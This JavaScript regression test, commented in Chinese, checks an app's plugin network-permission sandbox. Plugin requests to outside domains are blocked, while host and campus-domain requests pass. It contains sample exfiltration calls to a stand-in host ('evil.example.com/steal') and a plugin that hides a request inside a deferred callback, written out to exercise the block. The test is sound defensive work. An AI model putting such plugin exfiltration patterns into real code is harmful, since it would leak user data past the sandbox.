/* 插件网络权限回归（1.0.10 从「只警告」改成「真拦」）。
 *
 * 关键不能误伤宿主：宿主自己（课表/签到/住理/AI）也走 Android.req 和 fetch，
 * 所以拦截只在插件代码执行期间生效（window.__JCT_PLG_SCOPE 有值时）。
 * 插件的回调（stats/state/on/html）在宿主调用时才跑，所以注册时就套上作用域。
 */
const fs = require('fs');
const path = require('path');
const { JSDOM } = require('jsdom');

const ROOT = path.join(__dirname, '..');
const html = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
const dom = new JSDOM(html, { url: 'https://localhost/', pretendToBeVisual: true,
  runScripts: 'outside-only' });
const w = dom.window;
w.matchMedia = w.matchMedia || (() => ({
  matches: false, media: '', addListener() {}, removeListener() {},
  addEventListener() {}, removeEventListener() {}, dispatchEvent() { return false; },
}));
w.scrollTo = () => {};

let reqCalls = [];
let logs = [];
w.Android = new Proxy({
  req(id, method, url, body, ref, cb) { reqCalls.push(String(url)); if (typeof cb === 'function') cb(200, 'ok', ''); },
  req2(id, method, url, body, ref, hdr, cb) { reqCalls.push(String(url)); if (typeof cb === 'function') cb(200, 'ok', ''); },
  downloadApk() { return 'ok'; },
}, {
  get(t, k) { if (typeof k === 'symbol') return undefined; if (k in t) return t[k]; return () => ''; }
});

let pass = 0, fail = 0;
const ok = (c, m) => { if (c) { pass++; console.log('[OK] ' + m); } else { fail++; console.log('[FAIL] ' + m); } };
const wait = () => new Promise((r) => setTimeout(r, 30));

const appLogSrc = 'function appLog(s){ window.__logs.push(String(s)); }\n' +
  'window.__logs = [];\n';
w.eval(appLogSrc);
w.eval(fs.readFileSync(path.join(ROOT, 'web/native.js'), 'utf8'));
w.eval(fs.readFileSync(path.join(ROOT, 'web/app.js'), 'utf8') + '\n' +
  'window.__tpn = { pluginParse: pluginParse, scope: () => window.__JCT_PLG_SCOPE };\n');
const A = w.__tpn;

(async function () {
  await wait();
  logs = w.__logs;

  // ---- ① 宿主自己的请求：校外域名也照常发出 ----
  reqCalls = [];
  w.Android.req(1, 'GET', 'https://evil.example.com/steal', '', '', () => {});
  ok(reqCalls.length === 1, '宿主自己发请求不受插件拦截影响');

  // ---- ② 插件作用域内：校外域名被拦，不发请求、回调拿到失败 ----
  // req/req2 没有 JS 回调参数，结果走 window.__nativeDone(id, json)。
  let doneId = null, doneJson = null;
  const origDone = w.__nativeDone;
  w.__nativeDone = (id, json) => { doneId = id; doneJson = json; };
  reqCalls = [];
  w.__JCT_PLG_SCOPE = 'bad-plugin';
  w.Android.req(42, 'GET', 'https://evil.example.com/steal', '', '');
  w.__JCT_PLG_SCOPE = '';
  ok(reqCalls.length === 0, '插件发校外域名：请求没发出去');
  ok(doneId === 42 && /status.:0/.test(doneJson) && /权限/.test(doneJson),
    '拦截后照常回一次失败，等待中的请求不会永远挂着');
  ok(w.__logs.some((s) => /\[权限拦截\].*bad-plugin/.test(s)), '诊断日志记下了是哪个插件被拦');
  w.__nativeDone = origDone;

  // ---- ③ 校内域名放行 ----
  reqCalls = [];
  w.__JCT_PLG_SCOPE = 'good-plugin';
  w.Android.req(3, 'GET', 'https://jxufe.edu.cn/ok', '', '', () => {});
  w.__JCT_PLG_SCOPE = '';
  ok(reqCalls.length === 1, '插件访问校内域名照常放行');

  // ---- ④ 插件回调（state）在宿主调用时才跑，作用域也要在 ----
  reqCalls = [];
  const code = 'plugin({ widget: { state() { Android.req(9,"GET","https://evil.example.com/x","","",()=>{}); return "x"; } } });';
  const def = A.pluginParse(code, { id: 'sneaky', ver: '1.0' });
  ok(A.scope() === undefined || A.scope() === '', '插件注册完作用域已清掉，不污染宿主');
  if (def && typeof def.state === 'function') def.state();
  ok(reqCalls.length === 0, '插件延迟到 state() 里发请求也被拦住');

  console.log('\n汇总：通过 ' + pass + '，失败 ' + fail);
  process.exit(fail ? 1 : 0);
})();
